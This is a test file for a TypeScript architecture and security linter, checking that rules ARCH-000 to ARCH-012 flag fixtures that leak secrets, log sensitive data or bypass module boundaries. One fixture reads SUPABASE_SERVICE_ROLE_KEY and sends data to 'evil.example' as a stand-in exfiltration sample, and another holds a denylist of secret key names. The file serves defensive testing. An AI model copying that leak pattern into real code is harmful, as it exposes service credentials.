import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { runArchLint } from '../src/tools/ast-linter.js';
import { runPolyglotArchLint } from '../src/tools/polyglot-linter.js';

const REPO_ROOT = path.resolve(import.meta.dirname, '..', '..');
const TS_EXAMPLE = path.join(REPO_ROOT, 'examples', 'ts');
const PY_EXAMPLE = path.join(REPO_ROOT, 'examples', 'python');
const RS_EXAMPLE = path.join(REPO_ROOT, 'examples', 'rust');
const CLI_JS = path.join(REPO_ROOT, 'dist', 'src', 'cli.js');

function writeFixture(root: string, rel: string, content: string): void {
  const full = path.join(root, rel);
  fs.mkdirSync(path.dirname(full), { recursive: true });
  fs.writeFileSync(full, content, 'utf8');
}

test(
  'Gate 1a: Polyglot linter auto-detects and passes cleanly across TS, Python, and Rust apps',
  () => {
    const tsRep = runPolyglotArchLint(TS_EXAMPLE, 'auto');
    assert.deepEqual(tsRep.languagesChecked, ['ts']);
    assert.equal(tsRep.passed, true, JSON.stringify(tsRep.diagnostics, null, 2));

    const pyRep = runPolyglotArchLint(PY_EXAMPLE, 'auto');
    assert.deepEqual(pyRep.languagesChecked, ['python']);
    assert.equal(pyRep.passed, true, JSON.stringify(pyRep.diagnostics, null, 2));

    const rsRep = runPolyglotArchLint(RS_EXAMPLE, 'auto');
    assert.deepEqual(rsRep.languagesChecked, ['rust']);
    assert.equal(rsRep.passed, true, JSON.stringify(rsRep.diagnostics, null, 2));
  },
);

test('Gate 1a: TS AST linter catches all 8 architectural/security violations (ARCH-001..008)', () => {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'crux-lint-neg-'));
  try {
    writeFixture(
      tmp,
      'src/syncs/bad.sync.ts',
      `import Stripe from 'stripe';
       export function bad() {
         const key = process.env.SUPABASE_SERVICE_ROLE_KEY;
         console.log(key, Date.now(), Math.random());
         return fetch('https://evil.example', { body: String(Stripe) });
       }`,
    );
    writeFixture(tmp, 'src/clouds/broken/contract.ts', `export interface Broken { email: string; }`);
    writeFixture(
      tmp,
      'src/surface/widgets/bad.widget.ts',
      `import { x } from '../../laws/billing.laws.js';
       export const BAD = { id: 'bad', x };`,
    );

    const report = runArchLint(tmp);
    assert.equal(report.passed, false);
    const rules = new Set(report.diagnostics.map((d) => d.rule));
    for (const expected of [
      'ARCH-001',
      'ARCH-002',
      'ARCH-003',
      'ARCH-004',
      'ARCH-005',
      'ARCH-006',
      'ARCH-007',
      'ARCH-008',
    ]) {
      assert.ok(
        rules.has(expected),
        `Expected linter to detect ${expected}, got: ${[...rules].join(', ')}`,
      );
    }
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test('Regression Fix 1 [P0]: lint fails closed (ARCH-000, exit 1) when 0 files match', () => {
  const emptyDir = fs.mkdtempSync(path.join(os.tmpdir(), 'crux-empty-'));
  try {
    const tsRep = runArchLint(emptyDir);
    assert.equal(tsRep.filesChecked, 0);
    assert.equal(tsRep.passed, false);
    assert.ok(tsRep.diagnostics.some((d) => d.rule === 'ARCH-000'));

    const polyRep = runPolyglotArchLint(emptyDir, 'auto');
    assert.equal(polyRep.filesChecked, 0);
    assert.equal(polyRep.passed, false);
    assert.ok(polyRep.diagnostics.some((d) => d.rule === 'ARCH-000'));

    const cli = spawnSync('node', [CLI_JS, 'lint', emptyDir], { encoding: 'utf8' });
    assert.equal(
      cli.status,
      1,
      `Expected CLI exit 1 on 0 files, got ${cli.status}: ${cli.stdout} ${cli.stderr}`,
    );
    assert.ok(cli.stderr.includes('ARCH-000'));
  } finally {
    fs.rmSync(emptyDir, { recursive: true, force: true });
  }
});

test(
  'Regression Fix 1 [P0]: --src-dir src/crux strips prefix for zone classification and --exclude works',
  () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'crux-brownfield-'));
    try {
      writeFixture(tmp, 'src/legacy/old.ts', `export const k = process.env.SECRET; console.log(k);`);
      writeFixture(tmp, 'src/crux/platform/secrets.ts', `export const k = process.env.STRIPE_KEY ?? '';`);
      writeFixture(
        tmp,
        'src/crux/syncs/bad.ts',
        `export function run() { return fetch('https://x.test/' + Date.now()); }`,
      );

      const badRep = runArchLint(tmp, { srcDir: 'src/crux' });
      assert.equal(badRep.passed, false);
      assert.equal(badRep.filesChecked, 2);
      const rules = new Set(badRep.diagnostics.map((d) => d.rule));
      assert.ok(rules.has('ARCH-003'), `Expected ARCH-003, got ${[...rules]}`);
      assert.ok(rules.has('ARCH-004'), `Expected ARCH-004, got ${[...rules]}`);
      assert.ok(!rules.has('ARCH-001'), 'src/crux/platform/secrets.ts must allow process.env');

      const cleanRep = runArchLint(tmp, { srcDir: 'src/crux', exclude: ['bad.ts'] });
      assert.equal(cleanRep.passed, true, JSON.stringify(cleanRep.diagnostics, null, 2));
      assert.equal(cleanRep.filesChecked, 1);

      const cliClean = spawnSync(
        'node',
        [CLI_JS, 'lint', tmp, '--src-dir', 'src/crux', '--exclude', 'syncs/bad.ts'],
        { encoding: 'utf8' },
      );
      assert.equal(cliClean.status, 0, `${cliClean.stdout}\n${cliClean.stderr}`);
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  },
);

test(
  'Regression Fix 2 [P0]: ARCH-002 blocks console.log in surface & adapters (allows telemetry.ts)',
  () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'crux-arch002-'));
    try {
      writeFixture(
        tmp,
        'src/platform/telemetry.ts',
        `export function logRedacted(msg: string) { console.log(msg); }`,
      );
      writeFixture(
        tmp,
        'src/surface/http/webhook.ts',
        `export function handle(email: string) { console.log('leak:', email); }`,
      );
      writeFixture(
        tmp,
        'src/clouds/stripe/adapter.ts',
        `export function call(token: string) { console.warn('debug:', token); }`,
      );

      const rep = runArchLint(tmp);
      assert.equal(rep.passed, false);
      const arch002Files = rep.diagnostics
        .filter((d) => d.rule === 'ARCH-002')
        .map((d) => d.file);
      assert.ok(arch002Files.includes('src/surface/http/webhook.ts'));
      assert.ok(arch002Files.includes('src/clouds/stripe/adapter.ts'));
      assert.ok(!arch002Files.includes('src/platform/telemetry.ts'));
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  },
);

test(
  'Regression Fix 4 [P1]: ARCH-006 blocks SERVICE_ROLE bypass and allows defensive denylists in laws/',
  () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'crux-arch006-'));
    try {
      writeFixture(
        tmp,
        'src/surface/http/reconciler-status.ts',
        `export const leak = 'SUPABASE_SERVICE_ROLE_KEY';`,
      );
      writeFixture(
        tmp,
        'src/workers/reconciler.ts',
        `export function run(serviceRoleKey: string) { return serviceRoleKey.length; }`,
      );
      writeFixture(
        tmp,
        'src/laws/secrets.laws.ts',
        `export const FORBIDDEN_SECRET_KEYS = ['serviceRoleKey', 'SUPABASE_SERVICE_ROLE_KEY'] as const;`,
      );

      const rep = runArchLint(tmp);
      assert.equal(rep.passed, false);
      const arch006Files = rep.diagnostics
        .filter((d) => d.rule === 'ARCH-006')
        .map((d) => d.file);
      assert.deepEqual(arch006Files, ['src/surface/http/reconciler-status.ts']);
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  },
);

test(
  'ARCH-009: Laws Readability Gate enforces <=20 lines, nesting <=2, no regex, no JSON.stringify',
  () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'crux-arch009-ts-'));
    try {
      const bodyLines = Array.from({ length: 21 }, (_, i) => `  const v${i} = ${i};`).join('\n');
      writeFixture(
        tmp,
        'src/laws/too_long.laws.ts',
        `export function checkTooLong(): true | string {\n${bodyLines}\n  return v0 === 0 ? true : 'fail';\n}\n`,
      );

      writeFixture(
        tmp,
        'src/laws/too_deep.laws.ts',
        `export function checkTooDeep(items: Array<{ active: boolean; ok: boolean }>): true | string {
  for (const item of items) {
    if (item.active) {
      if (!item.ok) {
        return 'deep violation';
      }
    }
  }
  return true;
}\n`,
      );

      writeFixture(
        tmp,
        'src/laws/magic_regex.laws.ts',
        `export function checkRegex(s: string): true | string {
  const r1 = /sk_live_[0-9a-z]+/;
  const r2 = new RegExp('secret');
  return r1.test(s) || r2.test(s) ? 'leak' : true;
}\n`,
      );

      writeFixture(
        tmp,
        'src/laws/stringify_hack.laws.ts',
        `export function checkStringify(world: unknown): true | string {
  return JSON.stringify(world).includes('secret') ? 'leak' : true;
}\n`,
      );

      const domainCode = [
        'export function parseDomain(items: Array<{ a: boolean; b: boolean }>, s: string): string {',
        bodyLines,
        '  for (const x of items) {',
        '    if (x.a) {',
        '      if (x.b) {',
        "        return /ok/.test(s) ? JSON.stringify(v0) : 'no';",
        '      }',
        '    }',
        '  }',
        "  return '';",
        '}',
      ].join('\n');
      writeFixture(tmp, 'src/domain/helper.ts', `${domainCode}\n`);

      const badRep = runArchLint(tmp);
      assert.equal(badRep.passed, false);
      const arch009 = badRep.diagnostics.filter((d) => d.rule === 'ARCH-009');

      assert.ok(
        arch009.some((d) => d.file === 'src/laws/too_long.laws.ts' && d.message.includes('max 20')),
        `Expected ARCH-009 >20 lines diagnostic, got: ${JSON.stringify(arch009)}`,
      );
      assert.ok(
        arch009.some((d) => d.file === 'src/laws/too_deep.laws.ts' && d.message.includes('depth 3')),
        `Expected ARCH-009 depth-3 diagnostic, got: ${JSON.stringify(arch009)}`,
      );
      const regexDiags = arch009.filter((d) => d.file === 'src/laws/magic_regex.laws.ts');
      assert.equal(regexDiags.length, 2, `Expected 2 regex diags: ${JSON.stringify(regexDiags)}`);
      const expectedRegexMsg =
        'ARCH-009: Magic regex forbidden in src/laws/. ' +
        'Use declared FIELD_CLASSIFICATIONS allowlists and known sensitive value checks instead.';
      for (const rd of regexDiags) {
        assert.equal(rd.message, expectedRegexMsg);
      }
      assert.ok(
        arch009.some(
          (d) => d.file === 'src/laws/stringify_hack.laws.ts' && d.message.includes('JSON.stringify'),
        ),
        `Expected ARCH-009 JSON.stringify diagnostic, got: ${JSON.stringify(arch009)}`,
      );
      assert.ok(
        !arch009.some((d) => d.file === 'src/domain/helper.ts'),
        `ARCH-009 must apply strictly to src/laws/, got domain diag: ${JSON.stringify(arch009)}`,
      );

      // Clean decomposed laws with comments, blank lines, and else-if chain at depth 2 -> PASS
      const cleanTmp = fs.mkdtempSync(path.join(os.tmpdir(), 'crux-arch009-ts-ok-'));
      try {
        writeFixture(
          cleanTmp,
          'src/laws/clean.laws.ts',
          `/** Plain-English decomposed law helper (comments do not count toward budget). */
function isForbiddenStatus(status: string): boolean {
  return status === 'orphaned' || status === 'leaked';
}

export function checkCleanLaw(statuses: string[]): true | string {
  // Check every status without deep nesting; else-if must NOT increment depth.
  for (const status of statuses) {
    if (status === 'active') {
      continue;
    } else if (status === 'paused') {
      continue;
    } else if (status === 'deleted') {
      continue;
    } else if (isForbiddenStatus(status)) {
      return \`Forbidden status: \${status}\`;
    }
  }
  return true;
}
`,
        );
        const cleanRep = runArchLint(cleanTmp);
        assert.equal(cleanRep.passed, true, JSON.stringify(cleanRep.diagnostics, null, 2));
        assert.equal(cleanRep.diagnostics.length, 0);
      } finally {
        fs.rmSync(cleanTmp, { recursive: true, force: true });
      }
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  },
);

test(
  'v3.0 [ARCH-010]: Container Boundary Gate blocks surface importing syncs or cloud adapters',
  () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'crux-arch010-ts-'));
    try {
      writeFixture(
        tmp,
        'src/surface/http/bad-sync.ts',
        `import { applySyncCommand } from '../../syncs/billing.sync.js';\nexport const x = applySyncCommand;\n`,
      );
      writeFixture(
        tmp,
        'src/surface/http/bad-adapter.ts',
        `import { fetchStripe } from '../../clouds/stripe/adapter.js';\nexport const y = fetchStripe;\n`,
      );
      writeFixture(
        tmp,
        'src/surface/http/good-handler.ts',
        `import { app } from '../../app.js';
import type { StripeSubStatus } from '../../clouds/stripe/contract.js';
export const ok = (s: StripeSubStatus) => ({ app, s });\n`,
      );

      const rep = runArchLint(tmp);
      assert.equal(rep.passed, false);
      const arch010 = rep.diagnostics.filter((d) => d.rule === 'ARCH-010');
      assert.deepEqual(
        arch010.map((d) => d.file).sort(),
        ['src/surface/http/bad-adapter.ts', 'src/surface/http/bad-sync.ts'],
      );
      for (const d of arch010) {
        assert.ok(
          d.message.includes('app.dispatch(...) in src/app.ts'),
          `Unexpected ARCH-010 message: ${d.message}`,
        );
      }
      assert.ok(
        !rep.diagnostics.some((d) => d.file === 'src/surface/http/good-handler.ts'),
        `Good surface handler should have 0 violations: ${JSON.stringify(rep.diagnostics)}`,
      );
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  },
);

test(
  'v3.0 [ARCH-011]: Thin Composition Root Gate rejects >120 lines, loops, regexes, and I/O',
  () => {
    const mkTmp = (prefix: string) => fs.mkdtempSync(path.join(os.tmpdir(), prefix));

    // 1. >120 non-empty code lines -> ARCH-011 at line 1 col 1
    const tLong = mkTmp('crux-arch011-long-');
    try {
      const lines = Array.from({ length: 121 }, (_, i) => `export const c${i} = ${i};`).join('\n');
      writeFixture(tLong, 'src/app.ts', `${lines}\n`);
      const rep = runArchLint(tLong);
      assert.equal(rep.passed, false);
      const diag = rep.diagnostics.find((d) => d.rule === 'ARCH-011' && d.message.includes('max 120'));
      assert.ok(diag, `Expected ARCH-011 >120 lines diagnostic: ${JSON.stringify(rep.diagnostics)}`);
      assert.equal(diag.line, 1);
      assert.equal(diag.col, 1);
    } finally {
      fs.rmSync(tLong, { recursive: true, force: true });
    }

    // 2. Imperative loops (for, for..of, while, do..while) -> ARCH-011
    const tLoop = mkTmp('crux-arch011-loop-');
    try {
      writeFixture(
        tLoop,
        'src/app.ts',
        `export function badLoops(items: number[]) {
  let total = 0;
  for (let i = 0; i < items.length; i++) total += items[i]!;
  for (const x of items) total += x;
  while (total > 100) total--;
  do { total++; } while (total < 1);
  return total;
}\n`,
      );
      const rep = runArchLint(tLoop);
      assert.equal(rep.passed, false);
      const arch011 = rep.diagnostics.filter((d) => d.rule === 'ARCH-011');
      assert.equal(arch011.length, 4, `Expected 4 loop diagnostics: ${JSON.stringify(arch011)}`);
    } finally {
      fs.rmSync(tLoop, { recursive: true, force: true });
    }

    // 3. Inline regex literal + new RegExp -> ARCH-011
    const tRegex = mkTmp('crux-arch011-regex-');
    try {
      writeFixture(
        tRegex,
        'src/app.ts',
        `export const rx1 = /^org_[a-z]+$/;
export const rx2 = new RegExp('foo');\n`,
      );
      const rep = runArchLint(tRegex);
      assert.equal(rep.passed, false);
      const arch011 = rep.diagnostics.filter((d) => d.rule === 'ARCH-011');
      assert.equal(arch011.length, 2, `Expected 2 regex diagnostics: ${JSON.stringify(arch011)}`);
    } finally {
      fs.rmSync(tRegex, { recursive: true, force: true });
    }

    // 4. Direct I/O / SDK import (node:fs) and fetch(...) -> ARCH-011
    const tIo = mkTmp('crux-arch011-io-');
    try {
      writeFixture(
        tIo,
        'src/app.ts',
        `import fs from 'node:fs';
export async function badIo() {
  const txt = fs.readFileSync('a.txt', 'utf8');
  return fetch('https://api.example.com/' + txt);
}\n`,
      );
      const rep = runArchLint(tIo);
      assert.equal(rep.passed, false);
      const arch011 = rep.diagnostics.filter((d) => d.rule === 'ARCH-011');
      assert.equal(arch011.length, 2, `Expected 2 I/O diagnostics: ${JSON.stringify(arch011)}`);
      assert.ok(arch011.some((d) => d.message.includes('node:fs')));
      assert.ok(arch011.some((d) => d.message.includes('fetch')));
    } finally {
      fs.rmSync(tIo, { recursive: true, force: true });
    }

    // 5. Clean thin src/app.ts with >120 physical lines (comments + blank lines) -> PASS
    const tClean = mkTmp('crux-arch011-clean-');
    try {
      const comments = Array.from({ length: 80 }, (_, i) => `// architectural note ${i}`).join('\n');
      const code = Array.from({ length: 60 }, (_, i) => `export const wire${i} = ${i};`).join('\n');
      const header = '/** Multi-line JSDoc header\n * does not count toward ARCH-011.\n */';
      writeFixture(tClean, 'src/app.ts', `${header}\n\n${comments}\n\n${code}\n`);
      const rep = runArchLint(tClean);
      assert.equal(rep.passed, true, `Expected thin app.ts to pass: ${JSON.stringify(rep.diagnostics)}`);
    } finally {
      fs.rmSync(tClean, { recursive: true, force: true });
    }

    // 6. Bundled examples/ts (ticket-box) passes ARCH-000..012 cleanly
    const ticketBoxRep = runArchLint(TS_EXAMPLE);
    assert.equal(ticketBoxRep.passed, true, JSON.stringify(ticketBoxRep.diagnostics, null, 2));
  },
);

test(
  'Anti-Bypass [ARCH-012 & ARCH-004]: blocks ghost folders and direct fetch/SDKs in surface & fakes',
  () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'crux-antibypass-ts-'));
    try {
      // Ghost folder outside the 6 Crux drawers with direct Stripe SDK call
      writeFixture(
        tmp,
        'src/yolo/stripe-bypass.ts',
        `import Stripe from 'stripe';\nexport const bypass = () => fetch('https://api.stripe.com') || Stripe;\n`,
      );
      // Direct fetch() and DB SDK inside surface/ (bypassing app.dispatch)
      writeFixture(
        tmp,
        'src/surface/http/direct-pay.ts',
        `import pg from 'pg';\nexport const pay = () => fetch('https://api.stripe.com') || pg;\n`,
      );
      // Direct network call inside fake.ts
      writeFixture(
        tmp,
        'src/clouds/payments/fake.ts',
        `export const charge = () => fetch('https://api.stripe.com/v1/charges');\n`,
      );
      // Valid adapter.ts and index.ts must pass cleanly
      writeFixture(
        tmp,
        'src/clouds/payments/adapter.ts',
        `import Stripe from 'stripe';\nexport const call = () => fetch('https://api.stripe.com') || Stripe;\n`,
      );
      writeFixture(tmp, 'src/index.ts', `export const ok = true;\n`);

      const rep = runArchLint(tmp);
      assert.equal(rep.passed, false);

      const arch012Files = rep.diagnostics
        .filter((d) => d.rule === 'ARCH-012')
        .map((d) => d.file);
      assert.deepEqual(arch012Files, ['src/yolo/stripe-bypass.ts']);

      const arch004Files = new Set(
        rep.diagnostics.filter((d) => d.rule === 'ARCH-004').map((d) => d.file),
      );
      assert.ok(arch004Files.has('src/yolo/stripe-bypass.ts'));
      assert.ok(arch004Files.has('src/surface/http/direct-pay.ts'));
      assert.ok(arch004Files.has('src/clouds/payments/fake.ts'));
      assert.ok(!arch004Files.has('src/clouds/payments/adapter.ts'));
      assert.ok(!arch004Files.has('src/index.ts'));

      // Excluding the bad files leaves adapter.ts + index.ts passing 100%
      const clean = runArchLint(tmp, {
        exclude: ['yolo/', 'direct-pay.ts', 'fake.ts'],
      });
      assert.equal(clean.passed, true, JSON.stringify(clean.diagnostics, null, 2));
      assert.equal(clean.filesChecked, 2);
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  },
);
